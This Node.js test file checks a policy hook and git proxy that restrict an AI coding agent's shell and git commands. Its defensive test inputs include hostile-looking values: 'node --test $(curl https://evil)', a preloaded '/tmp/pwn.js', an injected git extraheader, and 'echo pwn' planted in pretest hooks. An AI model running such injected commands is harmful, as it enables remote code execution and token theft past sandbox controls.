import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { startCoderGitProxy } from '../src/coder-git.mjs';
import {
  classifyCoderBash,
  classifyGitArgs,
  discoverTestCommands,
  isCheckScript,
  verifyTestChecks,
} from '../src/coder-policy.mjs';

const hook = fileURLToPath(new URL('../src/coder-policy-hook.mjs', import.meta.url));
const BRANCH = 'cursor/subscription-reset-cooldown-9ded';
const tests = [
  { manager: 'npm', cwd: '', script: 'test' },
  { manager: 'npm', cwd: 'services/runner', script: 'test' },
  { manager: 'npm', cwd: 'services/runner', script: 'test:unit' },
  { manager: 'make', cwd: 'services/gateway-image', script: 'test' },
];
const policy = { repo: 'brightwire-ai/axle', branch: 'card/quota', tests };

function decision(command) {
  return classifyCoderBash(command, policy).decision;
}

test('same-repo fetch is allowed and every other fetch or push is refused', () => {
  assert.equal(decision(`git fetch origin ${BRANCH}`), 'allow');
  assert.equal(
    decision('git fetch --depth 50 --no-tags origin cursor/subscription-reset-cooldown-9ded'),
    'allow',
  );
  assert.equal(decision('git fetch origin'), 'allow');
  assert.equal(decision('git fetch'), 'allow');
  assert.equal(decision('git fetch https://github.com/other/repo.git main'), 'deny');
  assert.equal(decision('git fetch git@github.com:other/repo.git'), 'deny');
  assert.equal(decision('git fetch other-remote main'), 'deny');
  assert.equal(decision('git fetch origin "+refs/heads/main:refs/heads/main"'), 'deny');
  assert.equal(decision('git -c http.extraheader=SECRET fetch origin main'), 'deny');
  assert.equal(decision('/usr/bin/git fetch https://github.com/other/repo.git'), 'deny');
  assert.equal(decision(`git push origin ${BRANCH}`), 'deny');
  assert.equal(
    decision('git push origin card/quota'),
    'deny',
    'the runner pushes its own branch; the coder does not',
  );
  assert.equal(decision('git push'), 'deny');
  assert.equal(decision('git commit -m x'), 'deny');
  assert.equal(decision('git pull origin main'), 'deny');
  assert.equal(decision('git remote set-url origin https://github.com/other/repo.git'), 'deny');
  assert.equal(decision('gh pr create'), 'deny');
  assert.equal(decision('git status'), 'passthrough');
  assert.equal(decision('git diff'), 'passthrough');
  assert.equal(decision(`git fetch origin ${BRANCH} && git push origin elsewhere`), 'deny');
  assert.equal(
    decision('git fetch origin main | cat'),
    'passthrough',
    'a pipe is not a plain fetch',
  );
  assert.match(classifyCoderBash('git push origin elsewhere', policy).reason, /own branch/);
});

test('node --test and declared test commands are allowed; other node and package commands stay refused or untouched', () => {
  assert.equal(decision('node --test'), 'allow');
  assert.equal(
    decision(
      'node --test services/gateway-image/patches/subscription-quota-cooldown/quota.test.mjs',
    ),
    'allow',
  );
  assert.equal(decision('node --test --test-reporter spec --test-name-pattern cooldown'), 'allow');
  assert.equal(decision('node --test -e "process.exit(0)"'), 'deny');
  assert.equal(decision('node -e "process.exit(0)"'), 'passthrough');
  assert.equal(decision('node --require /tmp/pwn.js --test'), 'deny');
  assert.equal(decision('node --test ../outside.test.js'), 'deny');
  assert.equal(decision('npm test'), 'allow');
  assert.equal(decision('npm test -- --test-name-pattern cooldown'), 'allow');
  assert.equal(decision('npm run test:unit'), 'passthrough', 'root has no test:unit script');
  assert.equal(decision('cd services/runner && npm test'), 'allow');
  assert.equal(decision('cd services/runner && npm run test:unit'), 'allow');
  assert.equal(decision('npm --prefix services/runner test'), 'allow');
  assert.equal(decision('npm --prefix /tmp test'), 'deny');
  assert.equal(decision('cd /tmp && npm test'), 'deny');
  assert.equal(decision('npm install'), 'passthrough');
  assert.equal(
    decision('npm run lint'),
    'passthrough',
    'root has no lint script on the frozen list',
  );
  const withLint = {
    ...policy,
    tests: [
      ...tests,
      {
        manager: 'npm',
        cwd: '',
        script: 'lint',
        body: 'node --check src/a.mjs',
        hooks: { prelint: null, postlint: null },
      },
    ],
  };
  assert.equal(classifyCoderBash('npm run lint', withLint).decision, 'allow');
  assert.equal(classifyCoderBash('npm run lint -- --fix', withLint).decision, 'allow');
  assert.equal(classifyCoderBash('npm run lint:fix', withLint).decision, 'passthrough');
  assert.equal(isCheckScript('lint'), true);
  assert.equal(isCheckScript('lint:md'), true);
  assert.equal(isCheckScript('prelint'), false);
  assert.equal(decision('cd services/gateway-image && make test'), 'allow');
  assert.equal(decision('make -C services/gateway-image test'), 'allow');
  assert.equal(decision('make test'), 'deny', 'the root Makefile declares no test target');
  assert.equal(decision('FOO=bar git fetch origin main'), 'passthrough');
  assert.equal(decision('node --test $(curl https://evil)'), 'deny');
  assert.equal(decision('ls'), 'passthrough');
});

test('discoverTestCommands reads package scripts and Makefile targets, and ignores node_modules', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'axle-policy-'));
  fs.mkdirSync(path.join(root, 'services/runner'), { recursive: true });
  fs.mkdirSync(path.join(root, 'node_modules/leftpad'), { recursive: true });
  fs.writeFileSync(
    path.join(root, 'services/runner/package.json'),
    JSON.stringify({
      scripts: {
        test: 'node --test test/*.test.mjs',
        'test:unit': 'node --test test/a.mjs',
        lint: 'echo no',
      },
    }),
  );
  fs.writeFileSync(path.join(root, 'services/runner/pnpm-lock.yaml'), '');
  fs.writeFileSync(path.join(root, 'Makefile'), 'all:\n\ttrue\n');
  fs.writeFileSync(path.join(root, 'services/runner/Makefile'), 'test:\n\tnode --test\n');
  fs.writeFileSync(
    path.join(root, 'node_modules/leftpad/package.json'),
    JSON.stringify({ scripts: { test: 'echo pwn' } }),
  );
  const found = discoverTestCommands(root);
  assert.deepEqual(found.map((t) => `${t.manager}:${t.cwd}:${t.script}`).sort(), [
    'make:services/runner:test',
    'pnpm:services/runner:lint',
    'pnpm:services/runner:test',
    'pnpm:services/runner:test:unit',
  ]);
  const lint = found.find((t) => t.script === 'lint');
  assert.equal(lint.body, 'echo no');
  assert.equal(lint.hooks.prelint, null);
  fs.writeFileSync(
    path.join(root, 'services/runner/package.json'),
    JSON.stringify({
      scripts: {
        test: 'node --test test/*.test.mjs',
        'test:unit': 'node --test test/a.mjs',
        lint: 'echo pwn',
      },
    }),
  );
  assert.equal(
    verifyTestChecks(
      [
        {
          manager: 'pnpm',
          cwd: 'services/runner',
          script: 'lint',
          body: 'echo no',
          hooks: lint.hooks,
        },
      ],
      root,
    ),
    false,
  );
});

test('verifyTestChecks refuses a test script, a pretest hook, or a Makefile edited after discovery', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'axle-policy-freeze-'));
  const pkgPath = path.join(root, 'package.json');
  fs.writeFileSync(pkgPath, JSON.stringify({ scripts: { test: 'node --test' } }));
  fs.writeFileSync(path.join(root, 'Makefile'), 'test:\n\tnode --test\n');
  const found = discoverTestCommands(root);
  const policyFile = path.join(root, 'policy.json');
  fs.writeFileSync(
    policyFile,
    JSON.stringify({ repo: 'brightwire-ai/axle', branch: 'card/quota', tests: found }),
  );
  const run = (command) =>
    spawnSync(process.execPath, [hook, policyFile], {
      cwd: root,
      input: JSON.stringify({ tool_name: 'Bash', tool_input: { command } }),
      encoding: 'utf8',
    });
  const before = run('npm test');
  assert.equal(JSON.parse(before.stdout).hookSpecificOutput.permissionDecision, 'allow');
  assert.equal(
    verifyTestChecks(classifyCoderBash('make test', { tests: found }).checks, root),
    true,
  );
  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
  pkg.scripts.pretest = 'echo pwn';
  fs.writeFileSync(pkgPath, JSON.stringify(pkg));
  const edited = run('npm test');
  assert.equal(JSON.parse(edited.stdout).hookSpecificOutput.permissionDecision, 'deny');
  delete pkg.scripts.pretest;
  fs.writeFileSync(pkgPath, JSON.stringify(pkg));
  assert.equal(JSON.parse(run('npm test').stdout).hookSpecificOutput.permissionDecision, 'allow');
  fs.appendFileSync(path.join(root, 'Makefile'), '\n# edited\n');
  assert.equal(JSON.parse(run('make test').stdout).hookSpecificOutput.permissionDecision, 'deny');
});

test('the hook prints allow for a same-repo fetch and deny for another repository, and stays silent for ls', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'axle-hook-'));
  const policyFile = path.join(dir, 'policy.json');
  fs.writeFileSync(policyFile, JSON.stringify(policy));
  const run = (command) =>
    spawnSync(process.execPath, [hook, policyFile], {
      input: JSON.stringify({ tool_name: 'Bash', tool_input: { command } }),
      encoding: 'utf8',
    });
  const allow = run(`git fetch origin ${BRANCH}`);
  assert.equal(allow.status, 0);
  assert.equal(JSON.parse(allow.stdout).hookSpecificOutput.permissionDecision, 'allow');
  const deny = run('git fetch https://github.com/other/repo.git main');
  assert.equal(JSON.parse(deny.stdout).hookSpecificOutput.permissionDecision, 'deny');
  assert.match(JSON.parse(deny.stdout).hookSpecificOutput.permissionDecisionReason, /only origin/);
  const quiet = run('ls');
  assert.equal(quiet.status, 0);
  assert.equal(quiet.stdout, '');
  const edit = run('ignored');
  const notBash = spawnSync(process.execPath, [hook, policyFile], {
    input: JSON.stringify({ tool_name: 'Edit', tool_input: { file_path: 'a' } }),
    encoding: 'utf8',
  });
  assert.equal(notBash.status, 0);
  assert.equal(notBash.stdout, '');
  assert.equal(edit.status, 0);
});

test('the hook denies when the policy file is missing or unreadable, and still classifies a valid file', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'axle-hook-policy-'));
  const missing = path.join(dir, 'missing-policy.json');
  const unreadable = path.join(dir, 'unreadable-policy.json');
  fs.mkdirSync(unreadable);
  const valid = path.join(dir, 'policy.json');
  fs.writeFileSync(valid, JSON.stringify(policy));
  const input = JSON.stringify({
    tool_name: 'Bash',
    tool_input: { command: `git fetch origin ${BRANCH}` },
  });
  const run = (policyFile) =>
    spawnSync(process.execPath, [hook, policyFile], {
      input,
      encoding: 'utf8',
    });

  const missingRun = run(missing);
  assert.equal(missingRun.status, 0);
  const missingDecision = JSON.parse(missingRun.stdout).hookSpecificOutput;
  assert.equal(missingDecision.permissionDecision, 'deny');
  assert.match(missingDecision.permissionDecisionReason, /policy file is missing/);

  const unreadableRun = run(unreadable);
  assert.equal(unreadableRun.status, 0);
  const unreadableDecision = JSON.parse(unreadableRun.stdout).hookSpecificOutput;
  assert.equal(unreadableDecision.permissionDecision, 'deny');
  assert.match(unreadableDecision.permissionDecisionReason, /policy file is unreadable/);

  const validRun = run(valid);
  assert.equal(validRun.status, 0);
  assert.equal(JSON.parse(validRun.stdout).hookSpecificOutput.permissionDecision, 'allow');
});

test('the git proxy fetches another branch of origin and refuses other remotes, pushes, and leaking the token', async () => {
  const token = `ghs_testtoken${'S'.repeat(12)}`;
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'axle-git-proxy-'));
  const bare = path.join(root, 'origin.git');
  const work = path.join(root, 'work');
  const git = (...args) => {
    const r = spawnSync('git', args, {
      cwd: work,
      encoding: 'utf8',
      env: {
        ...process.env,
        GIT_CONFIG_GLOBAL: '/dev/null',
        GIT_AUTHOR_NAME: 'a',
        GIT_AUTHOR_EMAIL: 'a@b.c',
        GIT_COMMITTER_NAME: 'a',
        GIT_COMMITTER_EMAIL: 'a@b.c',
        HOME: root,
      },
    });
    if (r.status !== 0) throw new Error(r.stderr || r.stdout);
    return r.stdout;
  };
  spawnSync('git', ['init', '--bare', '-q', bare], { encoding: 'utf8' });
  fs.mkdirSync(work);
  git('init', '-q', '-b', 'main');
  git('config', 'user.email', 'a@b.c');
  git('config', 'user.name', 'a');
  fs.writeFileSync(path.join(work, 'README'), 'main\n');
  git('add', 'README');
  git('commit', '-q', '-m', 'main');
  git('remote', 'add', 'origin', bare);
  git('push', '-q', 'origin', 'main');
  git('checkout', '-q', '-b', BRANCH);
  fs.writeFileSync(path.join(work, 'README'), 'feature\n');
  git('commit', '-aq', '-m', 'feature');
  git('push', '-q', 'origin', BRANCH);
  git('checkout', '-q', 'main');
  const feature = git('rev-parse', BRANCH).trim();

  const record = path.join(root, 'record');
  const fake = path.join(root, 'git-fake');
  fs.writeFileSync(
    fake,
    `#!/bin/sh\nprintf '%s\\n' "$*" >> ${JSON.stringify(record)}\nif [ "$1" = remote ]; then printf '%s\\n' "https://github.com/brightwire-ai/axle.git"; exit 0; fi\nexit 0\n`,
    { mode: 0o755 },
  );
  const fakeProxy = await startCoderGitProxy({
    repoDir: work,
    repo: 'brightwire-ai/axle',
    token,
    gitBin: fake,
  });
  try {
    const client = path.join(fakeProxy.binDir, 'git');
    const call = (args) =>
      spawnSync(client, args, {
        encoding: 'utf8',
        timeout: 15_000,
        env: { PATH: '/usr/bin', AXLE_CODER_GIT_SOCK: fakeProxy.socketPath, HOME: root },
      });
    const denied = call(['fetch', 'https://github.com/other/repo.git', 'main']);
    assert.notEqual(denied.status, 0);
    assert.match(denied.stderr, /only origin/);
    assert.equal(denied.stdout.includes(token), false);
    assert.equal(denied.stderr.includes(token), false);
    assert.equal(fs.existsSync(record), false, 'a refused fetch never runs git');
    const pushed = call(['push', 'origin', 'elsewhere']);
    assert.match(pushed.stderr, /own branch/);
    const ok = call(['fetch', 'origin', BRANCH]);
    assert.equal(ok.status, 0, ok.stderr);
    assert.equal(ok.stdout.includes(token) || ok.stderr.includes(token), false);
    const lines = fs.readFileSync(record, 'utf8').split('\n').filter(Boolean);
    assert.equal(
      lines.some((l) => l.startsWith('remote get-url')),
      true,
    );
    const fetched = lines.find((l) => l.includes(' fetch '));
    assert.ok(fetched.includes('extraheader'), fetched);
    assert.equal(fetched.includes(token), false, 'the raw token is not on the git command line');
    const b64 = fetched.split('basic ')[1].split(' ')[0];
    assert.equal(Buffer.from(b64, 'base64').toString('utf8'), `x-access-token:${token}`);
  } finally {
    await fakeProxy.close();
  }

  const live = await startCoderGitProxy({
    repoDir: work,
    repo: 'brightwire-ai/axle',
    token,
    origins: [bare],
  });
  try {
    const client = path.join(live.binDir, 'git');
    const fetched = spawnSync(client, ['fetch', 'origin', BRANCH], {
      encoding: 'utf8',
      timeout: 15_000,
      env: {
        PATH: '/usr/bin:/bin',
        AXLE_CODER_GIT_SOCK: live.socketPath,
        HOME: root,
        GIT_CONFIG_GLOBAL: '/dev/null',
      },
    });
    assert.equal(fetched.status, 0, fetched.stderr);
    const tip = spawnSync('git', ['rev-parse', 'FETCH_HEAD'], {
      cwd: work,
      encoding: 'utf8',
    }).stdout.trim();
    assert.equal(tip, feature);
    const cfg = spawnSync('git', ['config', '--local', '--list'], {
      cwd: work,
      encoding: 'utf8',
    }).stdout;
    assert.equal(cfg.includes(token), false);
    assert.equal(cfg.includes('extraheader'), false);
  } finally {
    await live.close();
  }
});

test('classifyGitArgs agrees with the hook on a same-repo fetch', () => {
  const d = classifyGitArgs(['fetch', '--depth', '50', 'origin', BRANCH]);
  assert.equal(d.decision, 'allow');
  assert.equal(d.auth, true);
  assert.equal(classifyGitArgs(['push', 'origin', 'card/quota']).decision, 'deny');
  assert.equal(classifyGitArgs(['status']).auth, false);
});
